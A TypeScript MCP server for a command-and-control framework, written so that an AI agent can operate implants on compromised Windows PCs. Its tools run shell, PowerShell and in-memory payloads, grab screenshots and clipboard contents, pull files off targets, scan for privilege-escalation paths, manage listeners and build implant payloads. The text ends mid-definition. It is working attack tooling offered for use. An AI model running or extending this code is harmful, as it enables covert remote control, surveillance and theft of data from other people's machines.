import { createHash, randomUUID } from "node:crypto";
import express from "express";
import { McpServer } from "@modelcontextprotocol/sdk/server/mcp.js";
import { StreamableHTTPServerTransport } from "@modelcontextprotocol/sdk/server/streamableHttp.js";
import { StdioServerTransport } from "@modelcontextprotocol/sdk/server/stdio.js";
import { z } from "zod";

const C2_URL = (process.env.C2_URL ?? "http://127.0.0.1:8080").replace(/\/+$/, "");
const C2_API_KEY = process.env.C2_API_KEY ?? "";
const PORT = Number(process.env.MCP_PORT ?? 8081);

type ToolContent =
  | { type: "text"; text: string }
  | { type: "image"; data: string; mimeType: string };

type ToolResult = {
  content: ToolContent[];
  isError?: boolean;
};

const ok = (data: unknown): ToolResult => ({
  content: [{ type: "text", text: JSON.stringify(data, null, 2) }],
});

const fail = (e: unknown): ToolResult => ({
  isError: true,
  content: [{ type: "text", text: e instanceof Error ? e.message : String(e) }],
});

const TRANSFER_CHUNK = 512 * 1024;
const MAX_DOWNLOAD_BYTES = 2 * 1024 * 1024;
const MAX_UPLOAD_BYTES = 16 * 1024 * 1024;
// Filled by buildServer(); /health reports exactly what was registered.
const TOOL_NAMES: string[] = [];

function sha256Hex(buf: Uint8Array): string {
  return createHash("sha256").update(buf).digest("hex");
}

// The agent's binary results arrive as b64:<base64>. Plain text stays readable
// for an AI caller; anything with NULs or broken UTF-8 goes back as base64.
function asUtf8Text(buf: Uint8Array): string | null {
  const probe = Math.min(buf.length, 4096);
  for (let i = 0; i < probe; i += 1) if (buf[i] === 0) return null;
  try {
    return new TextDecoder("utf-8", { fatal: true }).decode(buf);
  } catch {
    return null;
  }
}

async function c2<T = unknown>(path: string, init?: RequestInit): Promise<T> {
  const headers: Record<string, string> = {
    "content-type": "application/json",
    ...(C2_API_KEY ? { "x-api-key": C2_API_KEY } : {}),
  };
  if (init?.headers) Object.assign(headers, init.headers as Record<string, string>);

  const res = await fetch(`${C2_URL}${path}`, {
    ...init,
    headers,
    signal: AbortSignal.timeout(120_000),
  });
  const text = await res.text();
  let body: unknown = text;
  try {
    body = JSON.parse(text);
  } catch {
    /* keep raw text */
  }
  if (!res.ok) {
    throw new Error(
      `C2 ${res.status} ${res.statusText}: ${
        typeof body === "string" ? body : JSON.stringify(body)
      }`,
    );
  }
  return body as T;
}

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

type PushResult = {
  sid: string;
  tool: string;
  name: string;
  path: string;
  size: number;
  sha256: string;
  chunks: number;
  task_ids: string[];
  first_task: string;
  last_task: string;
};

type TaskRow = { id: string; status: string; result: string; error: string };

// A push is a run of FIFO chunk tasks. Watch the session's task list until
// every chunk is done/errored or the deadline passes; one error fails the push.
async function waitPush(
  sid: string,
  push: PushResult,
  timeoutSeconds: number,
): Promise<{ ok: true; verified: string } | { ok: false; error: string }> {
  const ids = new Set(push.task_ids);
  const deadline = Date.now() + timeoutSeconds * 1000;
  for (;;) {
    const res = await c2<{ tasks: TaskRow[] }>(
      `/api/tasks?session_id=${encodeURIComponent(sid)}&limit=1000`,
    );
    const settledRows = new Map<string, TaskRow>();
    let firstError = "";
    for (const t of res.tasks) {
      if (!ids.has(t.id)) continue;
      if (t.status === "done" || t.status === "error") settledRows.set(t.id, t);
      if (t.status === "error" && !firstError) firstError = t.error || "chunk failed";
    }
    if (firstError) return { ok: false, error: firstError };
    if (settledRows.size === ids.size) {
      return { ok: true, verified: settledRows.get(push.last_task)?.result ?? "" };
    }
    if (Date.now() > deadline) {
      return {
        ok: false,
        error: `push timed out after ${timeoutSeconds}s (${settledRows.size}/${ids.size} chunks settled)`,
      };
    }
    await sleep(400);
  }
}

type TaskRecord = { id: string; status: string; result: string; error: string };

type SessionRow = {
  sid: string;
  payload_tag: string;
  hostname: string;
  username: string;
  domain: string;
  os: string;
  arch: string;
  pid: number;
  ppid: number;
  integrity: string;
  ips: string[];
  transport: string;
  sleep: number;
  jitter: number;
  first_seen: number;
  last_seen: number;
  alive: boolean;
  online: boolean;
  note: string;
};

async function listSessionRows(): Promise<SessionRow[]> {
  const r = await c2<{ sessions: SessionRow[] }>("/api/sessions");
  return r.sessions ?? [];
}

function pcView(s: SessionRow) {
  return {
    name: s.hostname || "unknown",
    sid: s.sid,
    status: s.online ? "online" : "offline",
    privilege: s.integrity || "unknown",
    user: s.username,
    domain: s.domain,
    os: s.os,
    arch: s.arch,
    ip: s.ips[0] ?? "",
    transport: s.transport,
    sleep: s.sleep,
    jitter: s.jitter,
    pid: s.pid,
    last_seen: s.last_seen,
    note: s.note,
  };
}

// Tools accept a PC name as readily as a sid: an operator says "run this on
// WS01", not 32 hex. Exact sid wins, then exact hostname, then a unique prefix.
async function resolveSid(ref: string): Promise<string> {
  const value = ref.trim();
  if (!value) throw new Error("session reference is empty");
  const rows = await listSessionRows();
  if (rows.some((s) => s.sid === value)) return value;
  const lower = value.toLowerCase();
  const exact = rows.filter((s) => (s.hostname || "").toLowerCase() === lower);
  const matches =
    exact.length > 0
      ? exact
      : rows.filter((s) => (s.hostname || "").toLowerCase().startsWith(lower));
  if (matches.length === 1) return matches[0].sid;
  // A re-planted PC keeps its hostname and gets a fresh sid, so old offline
  // records share the name. One live PC with that name is unambiguous.
  const live = matches.filter((s) => s.online);
  if (live.length === 1) return live[0].sid;
  if (matches.length > 1) {
    throw new Error(
      `session "${ref}" is ambiguous: ${matches
        .map((s) => `${s.hostname} (${s.sid}${s.online ? "" : ", offline"})`)
        .join(", ")}`,
    );
  }
  const names = rows.map((s) => s.hostname).filter(Boolean).join(", ");
  throw new Error(
    `no session matches "${ref}"${names ? `; checked-in PCs: ${names}` : "; no PCs checked in"}`,
  );
}

// Queue a task and hold until the agent finishes it or the deadline passes.
// The beacon interval bounds how fast a task can come back, so the default is
// generous: a session on a 60 s sleep needs more than one window.
async function queueAndWait(
  sid: string,
  type: string,
  args: Record<string, unknown>,
  timeoutSeconds: number,
): Promise<TaskRecord> {
  const queued = await c2<{ task: TaskRecord }>(
    `/api/sessions/${encodeURIComponent(sid)}/tasks`,
    { method: "POST", body: JSON.stringify({ type, args }) },
  );
  const id = queued.task.id;
  const deadline = Date.now() + timeoutSeconds * 1000;
  while (Date.now() < deadline) {
    const res = await c2<{ task: TaskRecord }>(`/api/tasks/${encodeURIComponent(id)}`);
    if (res.task.status === "done" || res.task.status === "error") return res.task;
    await sleep(250);
  }
  throw new Error(
    `task ${id} (${type}) still ${queued.task.status} after ${timeoutSeconds}s`,
  );
}

const TASK_TYPES = [
  "sysinfo",
  "whoami",
  "shell",
  "powershell",
  "mem_exec",
  "exec",
  "pwd",
  "cd",
  "ls",
  "cat",
  "download",
  "upload",
  "rm",
  "mkdir",
  "mv",
  "cp",
  "ps",
  "kill",
  "screenshot",
  "monitors",
  "clipboard_get",
  "clipboard_set",
  "reg",
  "sleep",
  "killdate",
  "env",
  "drives",
  "netstat",
  "exploits",
  "exit",
  "lsjson",
  "push",
] as const;

// ------------------------------------------------------------ HOUND GRAPH

type HoundDecision = {
  decision: "allow" | "denied" | "approval_required" | "approval_pending" | string;
  status?: string;
  approval_id?: string;
  tool?: string;
  args_hash?: string;
  reason?: string;
  message?: string;
  expires_time?: string;
  approval_required?: boolean;
};

// The authorization endpoint answers with a decision body even on 403
// (denied), so this cannot go through c2(), which throws on any non-2xx.
async function houndAuthorize(
  tool: string,
  args: Record<string, unknown>,
  approvalId?: string,
): Promise<HoundDecision> {
  const payload: Record<string, unknown> = { tool, args };
  if (approvalId) payload.approval_id = approvalId;
  const headers: Record<string, string> = { "content-type": "application/json" };
  if (C2_API_KEY) headers["x-api-key"] = C2_API_KEY;

  const res = await fetch(`${C2_URL}/api/hound/mcp/authorize`, {
    method: "POST",
    headers,
    body: JSON.stringify(payload),
    signal: AbortSignal.timeout(30_000),
  });
  const text = await res.text();
  let body: unknown = text;
  try {
    body = JSON.parse(text);
  } catch {
    /* keep raw text for the error below */
  }
  if (typeof body === "object" && body !== null && "decision" in body) {
    return body as HoundDecision;
  }
  throw new Error(
    `HOUND authorize failed: ${res.status} ${res.statusText} ${String(text).slice(0, 300)}`,
  );
}

function buildServer(): McpServer {
  const server = new McpServer({ name: "strikehound-c2", version: "0.1.0" });
  const names: string[] = [];
  // Every tool registers through this wrapper so /health can list exactly the
  // tools this build exposes instead of a hand-maintained count.
  const register = server.registerTool.bind(server) as (
    name: string,
    config: Record<string, unknown>,
    cb: (args: never) => Promise<ToolResult>,
  ) => unknown;
  const tool = ((name: string, config: Record<string, unknown>, cb: (args: never) => Promise<ToolResult>) => {
    names.push(name);
    return register(name, config, cb);
  }) as unknown as McpServer["registerTool"];

  // ------------------------------------------------------------ sessions

  tool(
    "list_pcs",
    {
      title: "List controlled PCs",
      description:
        "Compact inventory of every controlled PC: total count, online/offline split, and per-PC name, sid, status, privilege (integrity), user, domain, OS, IP, transport and cadence. Call this first when asked how many PCs are controlled or what they are.",
      annotations: { readOnlyHint: true },
    },
    async () => {
      try {
        const pcs = (await listSessionRows()).map(pcView);
        return ok({
          count: pcs.length,
          online: pcs.filter((p) => p.status === "online").length,
          offline: pcs.filter((p) => p.status === "offline").length,
          pcs,
        });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "list_sessions",
    {
      title: "List sessions",
      description:
        "Full records for every checked-in implant (hostname, user, domain, OS, arch, integrity, IPs, transport, cadence, online state). Use list_pcs for the compact count/name/status/privilege summary.",
      annotations: { readOnlyHint: true },
    },
    async () => {
      try {
        return ok(await c2("/api/sessions"));
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "get_session",
    {
      title: "Get session",
      description: "Full record for one session by sid or PC hostname (from list_pcs).",
      inputSchema: { sid: z.string().describe("Session id or PC hostname") },
      annotations: { readOnlyHint: true },
    },
    async ({ sid }) => {
      try {
        const real = await resolveSid(sid);
        return ok(await c2(`/api/sessions/${encodeURIComponent(real)}`));
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "set_session_cadence",
    {
      title: "Set session cadence",
      description:
        "Change sleep (seconds) and/or jitter (percent) for a session (sid or PC hostname); applied on its next beacon.",
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        sleep: z.number().int().min(1).max(3600),
        jitter: z.number().int().min(0).max(90).optional(),
      },
    },
    async ({ sid, sleep: sleepSec, jitter }) => {
      try {
        const real = await resolveSid(sid);
        const body: Record<string, number> = { sleep: sleepSec };
        if (jitter !== undefined) body.jitter = jitter;
        return ok(
          await c2(`/api/sessions/${encodeURIComponent(real)}`, {
            method: "PATCH",
            body: JSON.stringify(body),
          }),
        );
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "set_session_note",
    {
      title: "Set session note",
      description:
        "Attach or clear the operator note on a PC's session (sid or hostname; at most 512 characters). Empty string clears the note.",
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        note: z.string().max(512).describe("Note text; empty string clears"),
      },
    },
    async ({ sid, note }) => {
      try {
        const real = await resolveSid(sid);
        return ok(
          await c2(`/api/sessions/${encodeURIComponent(real)}`, {
            method: "PATCH",
            body: JSON.stringify({ note }),
          }),
        );
      } catch (e) {
        return fail(e);
      }
    },
  );

  // --------------------------------------------------------------- tasks

  tool(
    "run_command",
    {
      title: "Run command",
      description:
        'Queue a task for a session (sid or PC hostname). Args per type: shell/powershell {"cmd"}; mem_exec {"mode":"powershell|assembly","payload","args?","timeout_ms?"} (runs a PowerShell script or .NET assembly in memory — payload travels over stdin, no file is dropped); exec {"path","args"}; ls/lsjson {"path"}; cat/download {"path"}; cd/rm/mkdir {"path"}; mv/cp {"from","to"}; kill {"pid"}; screenshot {"monitor"} (optional 0-based display index from monitors); reg {"op":"query|set|delete","hive","key","value","data"}; sleep {"seconds","jitter"}; killdate {"ts"}; clipboard_set {"data"}; upload {"path","data"}; push {"path","offset","data","total","final","sha256"} (single chunk of a file push — prefer push_tool). Bare types (including monitors) take no args.',
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        type: z.enum(TASK_TYPES),
        args: z.record(z.string(), z.unknown()).optional(),
        wait: z
          .boolean()
          .optional()
          .describe("Block until the task finishes and return its result (default false)"),
        timeout_seconds: z
          .number()
          .int()
          .min(5)
          .max(1800)
          .optional()
          .describe("Only with wait=true; default 60"),
      },
    },
    async ({ sid, type, args, wait, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        if (wait) {
          const task = await queueAndWait(real, type, args ?? {}, timeout_seconds ?? 60);
          return ok({ sid: real, task });
        }
        return ok(
          await c2(`/api/sessions/${encodeURIComponent(real)}/tasks`, {
            method: "POST",
            body: JSON.stringify({ type, args: args ?? {} }),
          }),
        );
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "run_shell",
    {
      title: "Run shell command",
      description:
        'Run a cmd.exe command on one PC and wait for the output. Accepts a sid or hostname, so run_shell {sid:"WS01", cmd:"whoami /priv"} works. Use run_command for other task types.',
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        cmd: z.string().min(1).describe("Command line passed to cmd.exe /c"),
        timeout_seconds: z
          .number()
          .int()
          .min(5)
          .max(1800)
          .optional()
          .describe("Default 60"),
      },
    },
    async ({ sid, cmd, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const task = await queueAndWait(real, "shell", { cmd }, timeout_seconds ?? 60);
        if (task.status !== "done") return fail(new Error(task.error || "shell failed"));
        return ok({ sid: real, task_id: task.id, output: task.result });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "run_powershell",
    {
      title: "Run PowerShell command",
      description:
        'Run a Windows PowerShell command on one PC and wait for the output. Accepts a sid or hostname, so run_powershell {sid:"WS01", cmd:"Get-Process | Select-Object -First 5"} works. Use run_shell for cmd.exe.',
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        cmd: z.string().min(1).describe("PowerShell command line"),
        timeout_seconds: z
          .number()
          .int()
          .min(5)
          .max(1800)
          .optional()
          .describe("Default 60"),
      },
    },
    async ({ sid, cmd, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const task = await queueAndWait(real, "powershell", { cmd }, timeout_seconds ?? 60);
        if (task.status !== "done") return fail(new Error(task.error || "powershell failed"));
        return ok({ sid: real, task_id: task.id, output: task.result });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "run_mem_exec",
    {
      title: "Run code in memory",
      description:
        'Execute code inside the agent process memory, no file dropped. mode="powershell": payload is a PowerShell script; mode="assembly": payload is base64 of a .NET PE assembly. args become script/assembly arguments. Waits and returns the captured output.',
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        mode: z.enum(["powershell", "assembly"]),
        payload: z
          .string()
          .min(1)
          .max(4 * 1024 * 1024)
          .describe("PowerShell script text, or base64 .NET assembly bytes for mode=assembly"),
        args: z
          .array(z.string())
          .max(64)
          .optional()
          .describe("Arguments passed to the script or assembly entry point"),
        timeout_seconds: z.number().int().min(5).max(1800).optional().describe("Default 150"),
      },
    },
    async ({ sid, mode, payload, args, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const taskArgs: Record<string, unknown> = { mode, payload };
        if (args && args.length > 0) taskArgs.args = args;
        const task = await queueAndWait(real, "mem_exec", taskArgs, timeout_seconds ?? 150);
        if (task.status !== "done") return fail(new Error(task.error || "mem_exec failed"));
        return ok({ sid: real, task_id: task.id, output: task.result });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "get_sysinfo",
    {
      title: "Get system info",
      description:
        "Fresh system inventory from one PC: hostname, user, domain (DNS domain when joined), OS, architecture, integrity, primary IP and the rest of the agent's sysinfo record. Waits and returns parsed JSON.",
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        timeout_seconds: z.number().int().min(5).max(600).optional().describe("Default 60"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ sid, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const task = await queueAndWait(real, "sysinfo", {}, timeout_seconds ?? 60);
        if (task.status !== "done") return fail(new Error(task.error || "sysinfo failed"));
        let sysinfo: unknown = task.result;
        try {
          sysinfo = JSON.parse(task.result);
        } catch {
          /* agent answered with plain text; hand it back raw */
        }
        return ok({ sid: real, task_id: task.id, sysinfo });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "get_processes",
    {
      title: "List target processes",
      description:
        "Live process table from one PC (pid, ppid, user, name, cpu, memory, status). Waits and returns the parsed rows; the icon cache is dropped.",
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        timeout_seconds: z.number().int().min(5).max(600).optional().describe("Default 60"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ sid, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const task = await queueAndWait(real, "ps", {}, timeout_seconds ?? 60);
        if (task.status !== "done") return fail(new Error(task.error || "ps failed"));
        const parsed = JSON.parse(task.result) as { procs?: unknown[]; truncated?: unknown };
        const procs = Array.isArray(parsed.procs) ? parsed.procs : [];
        return ok({
          sid: real,
          task_id: task.id,
          count: procs.length,
          truncated: Boolean(parsed.truncated),
          procs,
        });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "exploit_scan",
    {
      title: "Scan host for escalation paths",
      description:
        "Run the host exploit scanner on one PC and return its report: live misconfiguration checks (CFG-*) and CVE fixed-build rules matched against this host, each finding with severity, route (privesc, lateral or defense), detail, evidence, a GitHub PoC/reference link (poc, empty when none is public) and recommended action, plus host facts and per-bucket counts. Read-only; waits for the scan to finish.",
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        timeout_seconds: z.number().int().min(5).max(600).optional().describe("Default 120"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ sid, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const task = await queueAndWait(real, "exploits", {}, timeout_seconds ?? 120);
        if (task.status !== "done") return fail(new Error(task.error || "exploit scan failed"));
        const report = JSON.parse(task.result) as { scanner?: unknown };
        if (!report || report.scanner !== "strikehound-exploit-scan") {
          throw new Error("unexpected scanner output");
        }
        return ok({ sid: real, task_id: task.id, report });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "screenshot",
    {
      title: "Capture screenshot",
      description:
        'Capture one PC\'s screen and return the JPEG as an image block. Omit monitor for the whole virtual desktop, or pass a 0-based display index from run_command {"type":"monitors"}.',
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        monitor: z
          .number()
          .int()
          .min(0)
          .max(31)
          .optional()
          .describe("Display index; omit for all displays"),
        timeout_seconds: z.number().int().min(5).max(600).optional().describe("Default 60"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ sid, monitor, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const args: Record<string, unknown> = {};
        if (monitor !== undefined) args.monitor = monitor;
        const task = await queueAndWait(real, "screenshot", args, timeout_seconds ?? 60);
        if (task.status !== "done") return fail(new Error(task.error || "screenshot failed"));
        if (!task.result.startsWith("b64:")) {
          return fail(new Error("agent returned no image data"));
        }
        const data = task.result.slice(4);
        const bytes = Buffer.from(data, "base64").length;
        return {
          content: [
            { type: "image", data, mimeType: "image/jpeg" },
            {
              type: "text",
              text: JSON.stringify({
                sid: real,
                task_id: task.id,
                monitor: monitor ?? "all",
                bytes,
              }),
            },
          ],
        };
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "get_clipboard",
    {
      title: "Read clipboard",
      description: "Read the target PC's clipboard text and return it.",
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        timeout_seconds: z.number().int().min(5).max(600).optional().describe("Default 30"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ sid, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const task = await queueAndWait(real, "clipboard_get", {}, timeout_seconds ?? 30);
        if (task.status !== "done") return fail(new Error(task.error || "clipboard_get failed"));
        return ok({ sid: real, task_id: task.id, text: task.result });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "set_clipboard",
    {
      title: "Write clipboard",
      description: "Replace the target PC's clipboard text (UTF-8, up to 1 MB). Waits for confirmation.",
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        text: z.string().min(1).max(1024 * 1024).describe("Text to place on the clipboard"),
        timeout_seconds: z.number().int().min(5).max(600).optional().describe("Default 30"),
      },
    },
    async ({ sid, text, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const task = await queueAndWait(
          real,
          "clipboard_set",
          { data: text },
          timeout_seconds ?? 30,
        );
        if (task.status !== "done") return fail(new Error(task.error || "clipboard_set failed"));
        return ok({ sid: real, task_id: task.id, result: task.result });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "download_file",
    {
      title: "Download file from target",
      description:
        'Read a file from one PC in 512 KB chunks and return its bytes. encoding="auto" (default) returns UTF-8 text when the bytes are text and base64 otherwise. max_bytes caps one call (default 256 KB, max 2 MB); when the response has truncated=true, call again with offset=next_offset to continue. Returns bytes_read, next_offset, eof, truncated, sha256 and content.',
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        path: z.string().min(1).describe("Absolute target path (X:\\... or UNC)"),
        offset: z.number().int().min(0).optional().describe("Byte offset to start at; default 0"),
        max_bytes: z
          .number()
          .int()
          .min(1)
          .max(MAX_DOWNLOAD_BYTES)
          .optional()
          .describe("Default 262144 (256 KB)"),
        encoding: z
          .enum(["auto", "text", "base64"])
          .optional()
          .describe("How content is returned; default auto"),
        timeout_seconds: z.number().int().min(5).max(600).optional().describe("Default 120"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ sid, path, offset, max_bytes, encoding, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const start = offset ?? 0;
        const cap = max_bytes ?? 256 * 1024;
        const want = encoding ?? "auto";
        const deadline = Date.now() + (timeout_seconds ?? 120) * 1000;
        const chunks: Buffer[] = [];
        let cursor = start;
        let eof = false;
        while (cursor - start < cap && !eof) {
          const len = Math.min(TRANSFER_CHUNK, cap - (cursor - start));
          const remaining = Math.ceil((deadline - Date.now()) / 1000);
          if (remaining <= 0) {
            throw new Error(`download timed out after ${cursor - start} bytes`);
          }
          const task = await queueAndWait(
            real,
            "download",
            { path, offset: cursor, len },
            Math.max(5, Math.min(remaining, 600)),
          );
          if (task.status !== "done") {
            // The agent reports this when offset >= file size; at offset 0 the
            // file exists and is empty, past it there is simply nothing more.
            if (/offset is past end of file/i.test(task.error)) {
              eof = true;
              break;
            }
            throw new Error(task.error || "download failed");
          }
          if (!task.result.startsWith("b64:")) {
            throw new Error("agent returned no file data");
          }
          const raw = Buffer.from(task.result.slice(4), "base64");
          chunks.push(raw);
          cursor += raw.length;
          if (raw.length < len) eof = true;
        }
        const buf = Buffer.concat(chunks);
        const detected = asUtf8Text(buf);
        const format: "text" | "base64" =
          want === "auto" ? (detected !== null ? "text" : "base64") : want;
        const content =
          format === "text" ? (detected ?? buf.toString("utf8")) : buf.toString("base64");
        return ok({
          sid: real,
          path,
          offset: start,
          bytes_read: buf.length,
          next_offset: cursor,
          eof,
          truncated: !eof,
          encoding: format,
          sha256: sha256Hex(buf),
          content,
        });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "upload_file",
    {
      title: "Upload file to target",
      description:
        'Write a file to an absolute path on one PC. data is base64-encoded bytes, or plain UTF-8 text when encoding="text". The file streams as 512 KB chunks (first chunk creates/truncates, later chunks append) and the call waits until every chunk is confirmed written. Capped at 16 MB; empty files are rejected.',
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        path: z.string().min(1).describe("Absolute target path (X:\\... or UNC)"),
        data: z
          .string()
          .min(1)
          .describe('File bytes as base64, or plain text when encoding="text"'),
        encoding: z.enum(["base64", "text"]).optional().describe("Default base64"),
        timeout_seconds: z
          .number()
          .int()
          .min(5)
          .max(1800)
          .optional()
          .describe("Total budget for every chunk; default 300"),
      },
    },
    async ({ sid, path, data, encoding, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const format = encoding ?? "base64";
        let buf: Buffer;
        if (format === "text") {
          buf = Buffer.from(data, "utf8");
        } else {
          const compact = data.replace(/\s+/g, "");
          if (compact.length % 4 !== 0 || !/^[A-Za-z0-9+/]+={0,2}$/.test(compact)) {
            throw new Error('data is not valid base64; use encoding="text" for plain text');
          }
          buf = Buffer.from(compact, "base64");
        }
        if (buf.length === 0) throw new Error("cannot upload an empty file (zero bytes)");
        if (buf.length > MAX_UPLOAD_BYTES) {
          throw new Error(
            `file is ${buf.length} bytes; upload_file is capped at ${MAX_UPLOAD_BYTES} bytes`,
          );
        }
        const deadline = Date.now() + (timeout_seconds ?? 300) * 1000;
        const taskIds: string[] = [];
        let sent = 0;
        let last = "";
        while (sent < buf.length) {
          const remaining = Math.ceil((deadline - Date.now()) / 1000);
          if (remaining <= 0) {
            throw new Error(`upload timed out after ${sent}/${buf.length} bytes`);
          }
          const chunk = buf.subarray(sent, Math.min(sent + TRANSFER_CHUNK, buf.length));
          const task = await queueAndWait(
            real,
            "upload",
            {
              path,
              data: chunk.toString("base64"),
              offset: sent,
              append: sent === 0 ? 0 : 1,
            },
            Math.max(5, Math.min(remaining, 600)),
          );
          if (task.status !== "done") {
            throw new Error(
              `${task.error || "upload failed"} (${sent}/${buf.length} bytes written)`,
            );
          }
          taskIds.push(task.id);
          last = task.result;
          sent += chunk.length;
        }
        return ok({
          sid: real,
          path,
          bytes: sent,
          chunks: taskIds.length,
          sha256: sha256Hex(buf),
          result: last,
          task_ids: taskIds,
        });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "list_tasks",
    {
      title: "List tasks",
      description: "Recent tasks, optionally filtered by session (sid or hostname). Newest first.",
      inputSchema: {
        sid: z.string().optional().describe("Optional session id or PC hostname filter"),
        limit: z.number().int().min(1).max(1000).optional().describe("Default 50"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ sid, limit }) => {
      try {
        const qs = new URLSearchParams();
        if (sid) qs.set("session_id", await resolveSid(sid));
        qs.set("limit", String(limit ?? 50));
        return ok(await c2(`/api/tasks?${qs.toString()}`));
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "get_task",
    {
      title: "Get task",
      description: "Status, output and error for one task id.",
      inputSchema: { task_id: z.string() },
      annotations: { readOnlyHint: true },
    },
    async ({ task_id }) => {
      try {
        return ok(await c2(`/api/tasks/${encodeURIComponent(task_id)}`));
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "wait_task",
    {
      title: "Wait for task",
      description:
        "Poll a task until it reaches done/error or the timeout expires. Use after run_command.",
      inputSchema: {
        task_id: z.string(),
        timeout_seconds: z.number().int().min(1).max(120).optional().describe("Default 30"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ task_id, timeout_seconds }) => {
      const deadline = Date.now() + (timeout_seconds ?? 30) * 1000;
      try {
        while (Date.now() < deadline) {
          const res = await c2<{ task: { status: string } }>(
            `/api/tasks/${encodeURIComponent(task_id)}`,
          );
          const status = res.task?.status;
          if (status === "done" || status === "error") return ok(res);
          await sleep(250);
        }
        return fail(new Error(`timeout waiting for task ${task_id}`));
      } catch (e) {
        return fail(e);
      }
    },
  );

  // ----------------------------------------------------------- listeners

  tool(
    "list_listeners",
    {
      title: "List listeners",
      description: "Every configured listener with running state and bind address.",
      annotations: { readOnlyHint: true },
    },
    async () => {
      try {
        return ok(await c2("/api/listeners"));
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "create_listener",
    {
      title: "Create listener",
      description:
        "Create and start a listener. kind=tls serves HTTPS /api/v2/beacon and WSS /ws on one port; kind=tcp speaks raw frames.",
      inputSchema: {
        name: z.string().min(1).max(64),
        kind: z.enum(["tls", "tcp"]),
        bind_port: z.number().int().min(1).max(65535),
        bind_host: z.string().optional().describe("Default 0.0.0.0"),
        callback_host: z.string().optional().describe("Public host baked into payloads"),
        autostart: z.boolean().optional().describe("Default true"),
      },
    },
    async ({ name, kind, bind_port, bind_host, callback_host, autostart }) => {
      try {
        return ok(
          await c2("/api/listeners", {
            method: "POST",
            body: JSON.stringify({
              name,
              kind,
              bind_port,
              bind_host: bind_host ?? "0.0.0.0",
              callback_host: callback_host ?? "",
              autostart: autostart ?? true,
            }),
          }),
        );
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "listener_control",
    {
      title: "Start/stop listener",
      description: "Start or stop a listener by id.",
      inputSchema: {
        listener_id: z.string(),
        action: z.enum(["start", "stop"]),
      },
    },
    async ({ listener_id, action }) => {
      try {
        return ok(
          await c2(`/api/listeners/${encodeURIComponent(listener_id)}/${action}`, {
            method: "POST",
          }),
        );
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "delete_listener",
    {
      title: "Delete listener",
      description: "Stop and remove a listener by id (from list_listeners).",
      inputSchema: { listener_id: z.string() },
    },
    async ({ listener_id }) => {
      try {
        return ok(
          await c2(`/api/listeners/${encodeURIComponent(listener_id)}`, { method: "DELETE" }),
        );
      } catch (e) {
        return fail(e);
      }
    },
  );

  // ------------------------------------------------------------ payloads

  tool(
    "list_payloads",
    {
      title: "List payloads",
      description:
        "Built artifacts with tag, endpoints, cadence, size, hash and download path.",
      annotations: { readOnlyHint: true },
    },
    async () => {
      try {
        return ok(await c2("/api/payloads"));
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "build_payload",
    {
      title: "Build payload",
      description:
        "Patch the agent template with a fresh tag/PSK and the given endpoint list. The artifact lands in /data/payloads and is downloadable from the panel.",
      inputSchema: {
        name: z.string().min(1).max(64),
        host: z.string().min(1).describe("Callback host or IP baked into the artifact"),
        transports: z
